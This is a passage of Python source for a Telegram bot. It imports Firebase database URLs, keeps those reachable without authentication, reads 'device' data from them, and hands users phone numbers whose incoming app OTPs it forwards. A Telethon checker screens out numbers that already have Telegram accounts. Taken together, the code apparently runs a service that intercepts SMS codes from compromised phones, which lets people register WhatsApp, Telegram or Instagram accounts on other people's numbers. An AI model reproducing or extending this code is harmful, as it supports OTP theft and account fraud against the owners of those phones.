            "➕ <b>ADD FORCE JOIN CHANNEL</b>\n━━━━━━━━━━━━━━━━━━\n"
            "Send channel details below:\n\n"
            "<b>Public Channel:</b>\n"
            "• <code>@mychannel</code>\n"
            "• <code>Channel Name | @mychannel</code>\n\n"
            "<b>Private Channel:</b>\n"
            "• Simply forward any post from your private channel here!\n"
            "• <code>Channel Name | https://t.me/+link | -100xxxxxxxxxx</code>\n"
            "• Or just channel Chat ID: <code>-100xxxxxxxxxx</code>\n\n"
            "❌ Cancel: <code>/cancel</code>",
            parse_mode="HTML"
        )
        return

    ok, reply = await add_channel_auto(text, chat_id, ctx.bot)
    await update.message.reply_text(reply, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Force Join Menu", callback_data="admin_force_join")]]), parse_mode="HTML")

async def cmd_delchannel(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return

    args = ctx.args or []
    if not args:
        text_fj, kb_fj = render_force_join_list()
        await update.message.reply_text(
            f"{text_fj}\n\n<i>To delete via command: <code>/delchannel 1</code> or <code>/delchannel all</code></i>",
            reply_markup=kb_fj,
            parse_mode="HTML"
        )
        return

    arg = args[0].strip()
    if arg.lower() in ("all", "clear"):
        count = len(FORCE_JOIN_CHANNELS)
        FORCE_JOIN_CHANNELS.clear()
        await save_data_async()
        await update.message.reply_text(f"✅ <b>Removed all {count} channels!</b>", parse_mode="HTML")
        return

    # Try numeric index (1-based)
    if arg.isdigit():
        idx = int(arg) - 1
        if 0 <= idx < len(FORCE_JOIN_CHANNELS):
            removed = FORCE_JOIN_CHANNELS.pop(idx)
            await save_data_async()
            await update.message.reply_text(f"✅ <b>Removed channel:</b> {html.escape(removed.get('name', ''))}", parse_mode="HTML")
            return
        else:
            await update.message.reply_text(f"❌ Invalid channel number: {arg}. Use <code>/delchannel</code> to see list.")
            return

    # Try matching ID, username, link, chat_id or name
    removed = None
    for idx, ch in enumerate(FORCE_JOIN_CHANNELS):
        if (
            ch.get("id") == arg
            or ch.get("identifier") == arg
            or ch.get("invite_link") == arg
            or str(ch.get("chat_id")) == arg
            or ch.get("name", "").lower() == arg.lower()
        ):
            removed = FORCE_JOIN_CHANNELS.pop(idx)
            break

    if removed:
        await save_data_async()
        await update.message.reply_text(f"✅ <b>Removed channel:</b> {html.escape(removed.get('name', ''))}", parse_mode="HTML")
    else:
        await update.message.reply_text(f"❌ Channel not found matching <code>{html.escape(arg)}</code>.")

async def cmd_keys(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if not _is_admin_id(chat_id):
        await update.message.reply_text("❌ Admin only command.")
        return
    await update.message.reply_text(keys_list_text(), parse_mode="HTML")

async def cmd_ban(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if not _is_admin_id(chat_id):
        return
    args = ctx.args or []
    if not args:
        await update.message.reply_text("Usage: /ban USER_ID")
        return
    try:
        target_id = int(args[0])
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")
        return
    if target_id in all_users:
        all_users[target_id]["banned"] = True
        DEVICE_SESSIONS.pop(target_id, None)
        user_focus.setdefault(ctx.bot.token, {}).pop(target_id, None)
        await save_data_async()
        await update.message.reply_text(f"🚫 <b>User <code>{target_id}</code> banned from the bot.</b>", parse_mode="HTML")
        try:
            await ctx.bot.send_message(target_id, "🚫 <b>You have been banned from using this bot by Admin.</b>", parse_mode="HTML")
        except Exception:
            pass
    else:
        await update.message.reply_text("❌ User not found.")

async def cmd_unban(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if not _is_admin_id(chat_id):
        return
    args = ctx.args or []
    if not args:
        await update.message.reply_text("Usage: /unban USER_ID")
        return
    try:
        target_id = int(args[0])
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")
        return
    if target_id in all_users:
        all_users[target_id]["banned"] = False
        await save_data_async()
        await update.message.reply_text(f"✅ <b>User <code>{target_id}</code> unbanned.</b>", parse_mode="HTML")
        try:
            await ctx.bot.send_message(target_id, "✅ <b>You have been unbanned by Admin! You can now use the bot.</b>", parse_mode="HTML")
        except Exception:
            pass
    else:
        await update.message.reply_text("❌ User not found.")

async def execute_broadcast(
    chat_id: int,
    source_message: telegram.Message,
    bot,
    is_main_bot: bool,
    bot_token: str,
    override_text: Optional[str] = None
) -> None:
    pending_action.pop(chat_id, None)
    users_db = all_users if is_main_bot else CLONES.get(bot_token, {}).get("users", {})

    targets = {
        int(uid) for uid in (set(users_db.keys()) | set(chats_registry.get(bot_token, set())))
        if str(uid).isdigit() and int(uid) > 0 and int(uid) != chat_id
    }

    if not targets:
        await source_message.reply_text("⚠️ <b>No users found to broadcast to.</b>", parse_mode="HTML")
        return

    wait_msg = await source_message.reply_text(
        f"⏳ <b>Broadcasting message to {len(targets)} users...</b>",
        parse_mode="HTML"
    )

    app_to_use = _main_app if is_main_bot else CLONES.get(bot_token, {}).get("app")
    bot_instance = app_to_use.bot if app_to_use else bot

    sem = asyncio.Semaphore(25)
    sent = 0
    failed = 0

    text_content = override_text or source_message.text or source_message.caption or ""

    async def send_bc(cid: int):
        nonlocal sent, failed
        async with sem:
            success = False
            if override_text:
                try:
                    await bot_instance.send_message(
                        chat_id=cid,
                        text=override_text,
                        parse_mode="HTML",
                        reply_markup=source_message.reply_markup
                    )
                    success = True
                except telegram.error.RetryAfter as e:
                    await asyncio.sleep(e.retry_after + 0.1)
                    try:
                        await bot_instance.send_message(
                            chat_id=cid,
                            text=override_text,
                            parse_mode="HTML",
                            reply_markup=source_message.reply_markup
                        )
                        success = True
                    except Exception:
                        pass
                except Exception:
                    pass
            else:
                # 1. Primary: copy_message preserves formatting, premium emojis, media, captions, buttons!
                try:
                    await bot_instance.copy_message(
                        chat_id=cid,
                        from_chat_id=source_message.chat.id,
                        message_id=source_message.message_id,
                        reply_markup=source_message.reply_markup
                    )
                    success = True
                except telegram.error.RetryAfter as e:
                    await asyncio.sleep(e.retry_after + 0.1)
                    try:
                        await bot_instance.copy_message(
                            chat_id=cid,
                            from_chat_id=source_message.chat.id,
                            message_id=source_message.message_id,
                            reply_markup=source_message.reply_markup
                        )
                        success = True
                    except Exception:
                        pass
                except Exception:
                    # 2. Fallback: forward_message
                    try:
                        await bot_instance.forward_message(
                            chat_id=cid,
                            from_chat_id=source_message.chat.id,
                            message_id=source_message.message_id
                        )
                        success = True
                    except telegram.error.RetryAfter as e:
                        await asyncio.sleep(e.retry_after + 0.1)
                        try:
                            await bot_instance.forward_message(
                                chat_id=cid,
                                from_chat_id=source_message.chat.id,
                                message_id=source_message.message_id
                            )
                            success = True
                        except Exception:
                            pass
                    except Exception:
                        if text_content:
                            try:
                                await bot_instance.send_message(
                                    chat_id=cid,
                                    text=text_content,
                                    entities=source_message.entities or source_message.caption_entities,
                                    reply_markup=source_message.reply_markup
                                )
                                success = True
                            except Exception:
                                pass
            if success:
                sent += 1
            else:
                failed += 1
            await asyncio.sleep(0.04)

    tasks = [send_bc(cid) for cid in targets]
    await asyncio.gather(*tasks, return_exceptions=True)

    await wait_msg.edit_text(
        "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f'<b>┃   <tg-emoji emoji-id="5408854995359524419">💎</tg-emoji> BROADCAST COMPLETE   ┃</b>\n'
        "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        f"✅ <b>Sent Successfully:</b> <code>{sent}</code>\n"
        f"❌ <b>Failed / Blocked :</b> <code>{failed}</code>\n"
        f"👥 <b>Total Targets    :</b> <code>{len(targets)}</code>",
        reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]),
        parse_mode="HTML"
    )

async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.effective_chat or not update.message:
        return
    chat_id = update.effective_chat.id
    if not (_is_admin_id(chat_id) or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        return

    # If replied to another message: broadcast that replied message immediately
    if update.message.reply_to_message:
        await execute_broadcast(chat_id, update.message.reply_to_message, ctx.bot, is_main_bot=True, bot_token=ctx.bot.token)
        return

    # If args passed (e.g. /bc Hello): broadcast that text immediately
    if ctx.args:
        text_to_send = update.message.text.split(None, 1)[1] if len(update.message.text.split(None, 1)) > 1 else " ".join(ctx.args)
        await execute_broadcast(chat_id, update.message, ctx.bot, is_main_bot=True, bot_token=ctx.bot.token, override_text=text_to_send)
        return

    pending_action[chat_id] = {"action": "broadcast_msg"}
    bc_prompt = (
        "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
        f'<b>┃    <tg-emoji emoji-id="5408854995359524419">💎</tg-emoji> PREMIUM BROADCAST   ┃</b>\n'
        "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
        "Send or Forward <b>ANY</b> message to broadcast:\n"
        "• Text / Posts with Premium Emojis\n"
        "• Photos, Videos & Media with Captions\n"
        "• Forwarded Posts from Channels\n"
        "• Buttons & Formatted Text\n\n"
        "<i>It will be delivered same-to-same to all users.</i>\n\n"
        "❌ To cancel, click below or send /cancel"
    )
    await update.message.reply_text(
        bc_prompt,
        reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel Broadcast", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]]),
        parse_mode="HTML"
    )

async def cmd_freemode(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if not _is_admin_id(chat_id):
        return
    global FREE_BOT_MODE
    args = ctx.args or []
    if args:
        arg = args[0].lower()
        if arg in ("on", "enable", "1", "true"):
            FREE_BOT_MODE = True
        elif arg in ("off", "disable", "0", "false"):
            FREE_BOT_MODE = False
        else:
            FREE_BOT_MODE = not FREE_BOT_MODE
    else:
        FREE_BOT_MODE = not FREE_BOT_MODE
    await save_data_async()
    status_text = "ENABLED ✅ (3 Free Devices/Day, 30 Mins Access)" if FREE_BOT_MODE else "DISABLED ❌ (Paid Mode Active)"
    await update.message.reply_text(f"🆓 <b>Free Bot Mode:</b> {status_text}", parse_mode="HTML")

async def cmd_setreflimit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if not _is_admin_id(chat_id):
        return
    args = ctx.args or []
    if len(args) < 2:
        await update.message.reply_text("Usage: <code>/setreflimit &lt;app_key&gt; &lt;count&gt;</code>\nExample: <code>/setreflimit telegram 2</code>", parse_mode="HTML")
        return
    ak = args[0].lower().strip()
    ak_map = {"tg": "telegram", "tele": "telegram", "wa": "whatsapp", "fb": "facebook", "ig": "instagram", "insta": "instagram"}
    ak = ak_map.get(ak, ak)
    try:
        cnt = int(args[1])
        if cnt <= 0:
            APP_REFERRAL_REQ.pop(ak, None)
        else:
            APP_REFERRAL_REQ[ak] = cnt
        await save_data_async()
        aname = APP_NAMES.get(ak, ak)
        await update.message.reply_text(f"✅ Set referral requirement for <b>{aname}</b> to <b>{cnt} Referrals per OTP</b>.", parse_mode="HTML")
    except ValueError:
        await update.message.reply_text("❌ Count must be an integer.", parse_mode="HTML")

async def cmd_setfreelimit(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    global DAILY_FREE_APP_OTP_LIMIT
    chat_id = update.effective_chat.id
    if not _is_admin_id(chat_id):
        return
    args = ctx.args or []
    if not args:
        await update.message.reply_text("Usage: <code>/setfreelimit &lt;count&gt;</code>\nExample: <code>/setfreelimit 5</code>", parse_mode="HTML")
        return
    try:
        cnt = int(args[0])
        if cnt <= 0:
            await update.message.reply_text("❌ Limit must be at least 1.", parse_mode="HTML")
            return
        DAILY_FREE_APP_OTP_LIMIT = cnt
        await save_data_async()
        await update.message.reply_text(f"✅ Daily free app OTP limit set to <b>{cnt} OTPs/day</b>.", parse_mode="HTML")
    except ValueError:
        await update.message.reply_text("❌ Limit must be an integer.", parse_mode="HTML")

async def cmd_settgsession(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    global TELEGRAM_SESSION_STRING, TELEGRAM_API_ID, TELEGRAM_API_HASH, TG_CHECKER_CLIENT
    chat_id = update.effective_chat.id if update.effective_chat else 0
    is_admin = (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS)
    if not is_admin:
        await update.message.reply_text("⛔️ Access Denied.")
        return
    args = ctx.args or []
    if not args:
        status_disp = "CONNECTED ✅" if TELEGRAM_SESSION_STRING else "NOT CONFIGURED ❌"
        await update.message.reply_text(
            f"📱 <b>TELEGRAM MTPROTO LIVE ACCOUNT CHECKER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"⚡ <b>Status:</b> <b>{status_disp}</b>\n\n"
            f"This checker uses Telegram's MTProto API (<code>ResolvePhoneRequest</code>) to verify every number directly with Telegram servers before giving it to any user.\n\n"
            f"• <b>PhoneNumberUnoccupied:</b> Number is 100% FRESH (No account exists on Telegram)\n"
            f"• <b>Occupied:</b> Account already exists -> Bot automatically blacklists it and tests next candidate!\n\n"
            f"<b>How to Connect:</b>\n"
            f"<code>/settgsession &lt;Telethon_Session_String&gt; [api_id] [api_hash]</code>\n\n"
            f"<i>To disconnect:</i> <code>/cleartgsession</code>",
            parse_mode="HTML"
        )
        return
    sess_str = args[0].strip()
    api_id = int(args[1]) if len(args) > 1 and args[1].isdigit() else 6
    api_hash = args[2].strip() if len(args) > 2 else "eb06d4abfb49dc3eeb1aeb98ae0f581e"

    wait_m = await update.message.reply_text("⏳ <i>Testing Telegram session with Telegram servers...</i>", parse_mode="HTML")
    try:
        if TG_CHECKER_CLIENT and TG_CHECKER_CLIENT.is_connected():
            await TG_CHECKER_CLIENT.disconnect()
        test_client = TelegramClient(StringSession(sess_str), api_id, api_hash)
        await test_client.connect()
        if not await test_client.is_user_authorized():
            await test_client.disconnect()
            await wait_m.edit_text("❌ <b>Session Invalid or Expired:</b> The provided Telethon session string is not logged in.", parse_mode="HTML")
            return
        me = await test_client.get_me()
        user_info = f"{me.first_name or ''} {me.last_name or ''} (@{me.username or me.id})"
        await test_client.disconnect()
        TELEGRAM_SESSION_STRING = sess_str
        TELEGRAM_API_ID = api_id
        TELEGRAM_API_HASH = api_hash
        TG_CHECKER_CLIENT = None
        await save_data_async()
        await wait_m.edit_text(
            f"✅ <b>TELEGRAM API LIVE CHECKER ACTIVE!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"👤 <b>Connected Account:</b> {html.escape(user_info)}\n"
            f"🆔 <b>API ID:</b> <code>{api_id}</code>\n\n"
            f"🚀 <b>Fully Working:</b> Every single Telegram number will now be pre-verified via Telegram API before allocation! Any number with an existing account will be auto-rejected!",
            parse_mode="HTML"
        )
    except Exception as e:
        await wait_m.edit_text(f"❌ <b>Connection Failed:</b> {html.escape(str(e))}", parse_mode="HTML")

async def cmd_cleartgsession(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    global TELEGRAM_SESSION_STRING, TG_CHECKER_CLIENT
    chat_id = update.effective_chat.id if update.effective_chat else 0
    if not (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
        return
    TELEGRAM_SESSION_STRING = ""
    if TG_CHECKER_CLIENT and TG_CHECKER_CLIENT.is_connected():
        await TG_CHECKER_CLIENT.disconnect()
    TG_CHECKER_CLIENT = None
    await save_data_async()
    await update.message.reply_text("✅ Telegram API checker session removed.", parse_mode="HTML")

def parse_firebase_raw_lines(raw_text: str) -> tuple[list[tuple[str, str]], int, list[str]]:
    """Parse raw text into (name, url) candidates, tracking duplicates and failed lines."""
    candidates: list[tuple[str, str]] = []
    skipped = 0
    failed: list[str] = []
    seen_in_batch = set()

    for raw_line in raw_text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#") or line.startswith("//") or line.startswith(";"):
            continue

        m = re.search(r"(https?://[^\s\"\'\,]+|[a-zA-Z0-9\-_]+\.firebaseio\.com[^\s\"\'\,]*)", line, re.I)
        if not m:
            failed.append(line)
            continue

        raw_url = m.group(1).strip()
        name = line[:m.start()].strip(" \t|=:-\"\'").strip()

        url = raw_url.strip("\"\',;()[]{}")
        url = re.sub(r"/\.json.*$", "", url, flags=re.I)
        url = url.rstrip("/")
        if url.startswith("//"):
            url = "https:" + url
        elif not url.startswith("http://") and not url.startswith("https://"):
            url = "https://" + url

        if not re.match(r"^https?://", url, re.I) or ".firebaseio.com" not in url.lower():
            failed.append(line)
            continue

        name = name.strip("\"\',;()[]{}")
        if not name:
            try:
                host = url.split("://", 1)[1].split("/", 1)[0]
                label = host.split(".", 1)[0]
                if label.endswith("-default-rtdb"):
                    label = label[:-len("-default-rtdb")]
                name = re.sub(r"[^A-Za-z0-9]+", "_", label).strip("_").title() or f"DB_{len(DATABASES)+1}"
            except Exception:
                name = f"DB_{len(DATABASES)+1}"

        if url in DATABASES.values() or url in seen_in_batch:
            skipped += 1
            continue

        seen_in_batch.add(url)
        candidates.append((name, url))

    return candidates, skipped, failed

async def check_firebase_url_working(session: aiohttp.ClientSession, name: str, url: str) -> tuple[str, str, bool]:
    """Test if a Firebase RTDB is truly alive and responding with HTTP 200."""
    try:
        check_url = f"{url}/.json?shallow=true"
        async with session.get(check_url, timeout=aiohttp.ClientTimeout(total=4)) as r:
            if r.status == 200:
                data = await r.json(content_type=None)
                if data is not None:
                    return name, url, True
            return name, url, False
    except Exception:
        return name, url, False

async def add_firebase_entries_async(raw_text: str, save_to_txt: bool = True) -> tuple[int, int, int, list[str]]:
    """ONLY adds Firebase DBs that respond HTTP 200 (fully working). Returns (added, skipped, dead, failed)."""
    candidates, skipped, failed = parse_firebase_raw_lines(raw_text)
    if not candidates:
        return 0, skipped, 0, failed

    session = await get_http_session()
    sem = asyncio.Semaphore(25)

    async def worker(n, u):
        async with sem:
            return await check_firebase_url_working(session, n, u)

    tasks = [worker(n, u) for n, u in candidates]
    results = await asyncio.gather(*tasks, return_exceptions=True)

    added = 0
    dead = 0
    new_entries_to_persist = []

    for res in results:
        if isinstance(res, Exception):
            dead += 1
            continue
        name, url, is_working = res
        if not is_working:
            dead += 1
            continue

        final_name = name
        cnt = 2
        while final_name in DATABASES:
            final_name = f"{name}_{cnt}"
            cnt += 1

        DATABASES[final_name] = url
        CUSTOM_DATABASES[final_name] = url
        new_entries_to_persist.append(f"{final_name}: {url}")
        added += 1

        async def fetch_new(tag=final_name, db_url=url):
            try:
                devs = await fetch_db_data(tag, db_url)
                GLOBAL_DEVICE_CACHE[tag] = devs
            except Exception:
                pass
        asyncio.create_task(fetch_new())

    if save_to_txt and new_entries_to_persist:
        try:
            with open(FIREBASE_TXT, "a", encoding="utf-8") as f:
                for entry in new_entries_to_persist:
                    f.write(entry + "\n")
        except Exception as e:
            tlog(f"Append to firebase.txt Error: {e}")

    return added, skipped, dead, failed

def add_firebase_entries(raw_text: str, save_to_txt: bool = False) -> tuple[int, int, list[str]]:
    candidates, skipped, failed = parse_firebase_raw_lines(raw_text)
    added = 0
    for name, url in candidates:
        if url in DATABASES.values():
            continue
        final_name = name
        cnt = 2
        while final_name in DATABASES:
            final_name = f"{name}_{cnt}"
            cnt += 1
        DATABASES[final_name] = url
        CUSTOM_DATABASES[final_name] = url
        added += 1
    return added, skipped, failed

async def on_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if ctx.bot.token != TOKEN or not _is_admin_id(chat_id):
        return

    # If admin is in broadcast mode, delegate document to on_text
    if pending_action.get(chat_id, {}).get("action") == "broadcast_msg":
        await on_text(update, ctx)
        return

    doc = update.message.document
    if not doc:
        return

    filename = (doc.file_name or "").lower()
    is_txt = (
        filename.endswith(".txt")
        or (doc.mime_type or "").startswith("text/")
        or filename.endswith(".json")
        or filename.endswith(".log")
        or "txt" in filename
    )

    try:
        tg_file = await doc.get_file()
        raw = await tg_file.download_as_bytearray()
        text = bytes(raw).decode("utf-8", errors="ignore")
    except Exception as e:
        await update.message.reply_text(f"❌ File read error: {e}")
        return

    if ".firebaseio.com" not in text and "http" not in text and not is_txt:
        await update.message.reply_text("❌ No Firebase URLs found in this file (please send a .txt file).")
        return

    wait_msg = await update.message.reply_text("⏳ <b>Testing Firebase URLs...</b>\nOnly fully working (HTTP 200) databases will be added...", parse_mode="HTML")
    added, skipped, dead, failed = await add_firebase_entries_async(text, save_to_txt=True)
    await save_data_async()

    msg = (
        "📄 <b>FIREBASE IMPORT RESULT</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"✅ <b>Working DBs Added:</b> {added}\n"
        f"❌ <b>Dead/Locked Skipped:</b> {dead}\n"
        f"⏭ <b>Duplicates Skipped:</b> {skipped}\n"
        f"🗄 <b>Total Working DBs in Bot:</b> {len(DATABASES)}"
    )
    if failed:
        msg += "\n\n⚠️ <i>Malformed lines:</i> " + str(len(failed))
    await wait_msg.edit_text(msg, parse_mode="HTML")

# ═══════════════════════════════════════════════════════
#  TELEGRAM STARS & HYPE PAYMENT HANDLERS
# ═══════════════════════════════════════════════════════

async def on_pre_checkout(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.pre_checkout_query
    if query:
        if is_under_maintenance(query.from_user.id):
            await query.answer(ok=False, error_message="Bot is currently under maintenance. Please try again later.")
            return
        await query.answer(ok=True)

async def on_successful_payment(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.message or not update.message.successful_payment:
        return
    payment = update.message.successful_payment
    stars_paid = payment.total_amount
    user = update.effective_user
    chat_id = update.effective_chat.id

    tlog(f"⭐ Stars payment received: {stars_paid} Stars from {user.id} (@{user.username})")

    try:
        await update.message.reply_text(
            f'<tg-emoji emoji-id="5368689436164923360">⭐</tg-emoji> <b>HYPE BOOST ACTIVATED!</b>\n'
            f'━━━━━━━━━━━━━━━━━━━━━━━━━\n'
            f'⭐ <b>Stars Received:</b> <code>{stars_paid} Stars</code>\n'
            f'⚡ <b>Priority Mode:</b> <code>10X Ultra-Fast Delivery Active</code>\n\n'
            f'<i>Your active session has been given highest network priority!</i>',
            parse_mode="HTML"
        )
    except Exception:
        pass

    await send_hype_log_to_group(
        bot=ctx.bot,
        user_id=user.id,
        user_name=user.first_name,
        username=user.username or "",
        stars_count=stars_paid
    )

# ═══════════════════════════════════════════════════════
#  CALLBACK QUERY HANDLER
# ═══════════════════════════════════════════════════════

async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    global FREE_BOT_MODE, MAINTENANCE_MODE, DAILY_FREE_APP_OTP_LIMIT, APP_REFERRAL_REQ, DISABLED_APPS, APP_OTP_COUNTS, AUTO_PROMO_ENABLED, AUTO_PROMO_INTERVAL_MINS, OTP_LOG_GROUP_ID
    query   = update.callback_query
    data    = query.data or ""
    chat_id = query.message.chat_id
    bot_token = ctx.bot.token
    
    is_main_bot = (bot_token == TOKEN)
    
    if not is_main_bot:
        if bot_token not in CLONES: 
            await query.answer("Bot disabled.", show_alert=True)
            return
        if time.time() > CLONES[bot_token]["expiry"]:
            await query.answer("Premium Expired.", show_alert=True)
            return
        users_db = CLONES[bot_token]["users"]
        is_admin = (chat_id == CLONES[bot_token]["creator"]) or (chat_id in ADMIN_IDS) or (chat_id in HIDDEN_ADMIN_IDS)
    else:
        users_db = all_users
        is_admin = (chat_id in ADMIN_IDS) or (chat_id in HIDDEN_ADMIN_IDS)

    if users_db.get(chat_id, {}).get("banned"):
        await query.answer("🚫 You are banned from using this bot.", show_alert=True)
        return

    if is_under_maintenance(chat_id, is_admin):
        if not data.startswith("admin_"):
            await query.answer("🔧 Bot is currently under maintenance. Please check back later!", show_alert=True)
            try:
                await query.edit_message_text(
                    f"🔧 <b>Bot Under Maintenance</b>\n━━━━━━━━━━━━━━━━━━\n{MAINTENANCE_MSG}\n\n<i>Our system is currently being upgraded. Please check back later!</i>",
                    parse_mode="HTML"
                )
            except Exception:
                pass
            return

    if is_spamming(chat_id):
        await query.answer("⚠️ Please slow down! Do not spam buttons.", show_alert=True)
        return

    await query.answer()

    if data != "redeem_info" and pending_action.get(chat_id, {}).get("action") == "redeem_key":
        pending_action.pop(chat_id, None)

    try:
        if is_main_bot and FORCE_JOIN_ENABLED and FORCE_JOIN_CHANNELS and data not in ("check_join", "close_msg"):
            if not (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS or is_admin):
                if not users_db.get(chat_id, {}).get("verified"):
                    not_joined = await check_membership(bot_token, ctx.bot, chat_id)
                    if not_joined:
                        await query.answer("❌ Please join our channels to use this feature!", show_alert=True)
                        await send_join_prompt(update, is_main_bot)
                        return
                    else:
                        users_db.setdefault(chat_id, {})["verified"] = True
                        asyncio.create_task(save_data_async())

        if data == "noop": return
        if data == "close_msg":
            try: await query.message.delete()
            except: pass
            return

        if data == "give_feedback":
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            pending_action[chat_id] = {"action": "feedback_photo"}
            fb_text = (
                f'<tg-emoji emoji-id="5967731730646308436">💬</tg-emoji> <b>COMMUNITY PROOF &amp; FEEDBACK</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n\n"
                f"Please send a <b>photo / screenshot proof</b> of your received OTP or service directly in this chat.\n\n"
                f"<i>After sending the photo, you will be prompted to type your feedback review.</i>\n\n"
                f"❌ Send /cancel to abort."
            )
            try:
                await query.message.reply_text(fb_text, parse_mode="HTML")
            except Exception:
                await safe_edit(query, fb_text)
            return

        if data == "check_join":
            if is_main_bot and FORCE_JOIN_ENABLED and FORCE_JOIN_CHANNELS:
                if not (chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS or is_admin):
                    not_joined = await check_membership(bot_token, ctx.bot, chat_id)
                    if not_joined:
                        ch_names = ", ".join(not_joined)
                        await query.answer(f"❌ You haven't joined yet:\n{ch_names}", show_alert=True)
                        return
            users_db.setdefault(chat_id, {})["verified"] = True
            chats_registry.setdefault(bot_token, set()).add(chat_id)
            await query.answer("✅ Verification successful! Welcome.", show_alert=False)
            try:
                await query.message.delete()
            except Exception:
                pass
            await send_welcome_dashboard(ctx.bot, chat_id, query.from_user, is_admin, bot_token)
            asyncio.create_task(save_data_async())
            if is_main_bot:
                asyncio.create_task(credit_referral_reward(chat_id, ctx.bot))
            return


        if data == "app_menu":
            text_out = build_app_menu_text(chat_id)
            kb = build_app_menu_keyboard(is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS, chat_id=chat_id)
            await safe_edit(query, text_out, reply_markup=kb)
            return

        if data == "app_view_active":
            act_s = ACTIVE_APP_SESSIONS.get(chat_id)
            if not act_s or act_s.get("expires_at", 0) <= time.time():
                await query.answer("Koi active number nahi hai. Naya number select karein!", show_alert=True)
                text_apps = build_app_menu_text(chat_id)
                kb_apps = build_app_menu_keyboard(is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS, chat_id=chat_id)
                await safe_edit(query, text_apps, reply_markup=kb_apps)
                return

            v_app_key = act_s.get("app_key", "")
            v_app_name = act_s.get("app_name", "Service")
            v_num = act_s.get("number", "")
            v_op = act_s.get("operator", "SIM")
            v_dev = act_s.get("device_id", "")
            rem_m = max(1, int(act_s.get("expires_at", 0) - time.time()) // 60)
            v_eid, v_char = APP_EMOJIS.get(v_app_key, ("5474348994605891991", "📱"))

            text_act_view = (
                f'<tg-emoji emoji-id="{v_eid}">{v_char}</tg-emoji> <b>{v_app_name.upper()} ACTIVE NUMBER</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<tg-emoji emoji-id="{v_eid}">{v_char}</tg-emoji> <b>Service Selected:</b> <b>{v_app_name}</b>\n'
                f'<tg-emoji emoji-id="{v_eid}">{v_char}</tg-emoji> <b>Phone Number:</b> <code>{v_num}</code>\n'
                f'<tg-emoji emoji-id="5424972470023104089">📶</tg-emoji> <b>Carrier / SIM:</b> {v_op}\n'
                f'<tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> <b>Validity:</b> {rem_m} Minutes Remaining\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<blockquote expandable><tg-emoji emoji-id="5260291556899831755">💬</tg-emoji> <b>Instructions:</b>\n'
                f'1. Copy this number: <code>{v_num}</code>\n'
                f'2. Enter it into <b>{v_app_name}</b> and request OTP.\n'
                f'3. Live OTP will be delivered directly here with 1-click copy.\n'
                f'<i>🔒 Only {v_app_name} OTP will be forwarded to you.</i></blockquote>\n\n'
                f'<tg-emoji emoji-id="{v_eid}">{v_char}</tg-emoji> <b>Waiting for {v_app_name} OTP...</b>'
            )
            kb_act_view = InlineKeyboardMarkup([
                [InlineKeyboardButton(f"📋 Copy Number: {v_num}", callback_data=f"cp:{v_num}", icon_custom_emoji_id="6071083332576218598")],
                [
                    InlineKeyboardButton("🔄 Change Number", callback_data=f"app_change:{v_app_key}:{v_dev}", icon_custom_emoji_id="5370715282044100355"),
                    InlineKeyboardButton("⚡ Hype (10 Stars)", callback_data=f"app_hype:{v_dev}", icon_custom_emoji_id="5368689436164923360")
                ],
                [
                    InlineKeyboardButton("❌ Cancel", callback_data="app_cancel", icon_custom_emoji_id="5967619945532494648")
                ]
            ])
            await safe_edit(query, text_act_view, reply_markup=kb_act_view)
            return

        if data.startswith("app_sel:") or data.startswith("app_sel_credit:") or data.startswith("app_sel_ref:"):
            is_credit_override = data.startswith("app_sel_credit:")
            is_ref_override = data.startswith("app_sel_ref:")
            app_key = data.split(":", 1)[1]
            user_data = users_db.setdefault(chat_id, _new_user_record(query.from_user))
            bal = user_data.get("coins", 0)
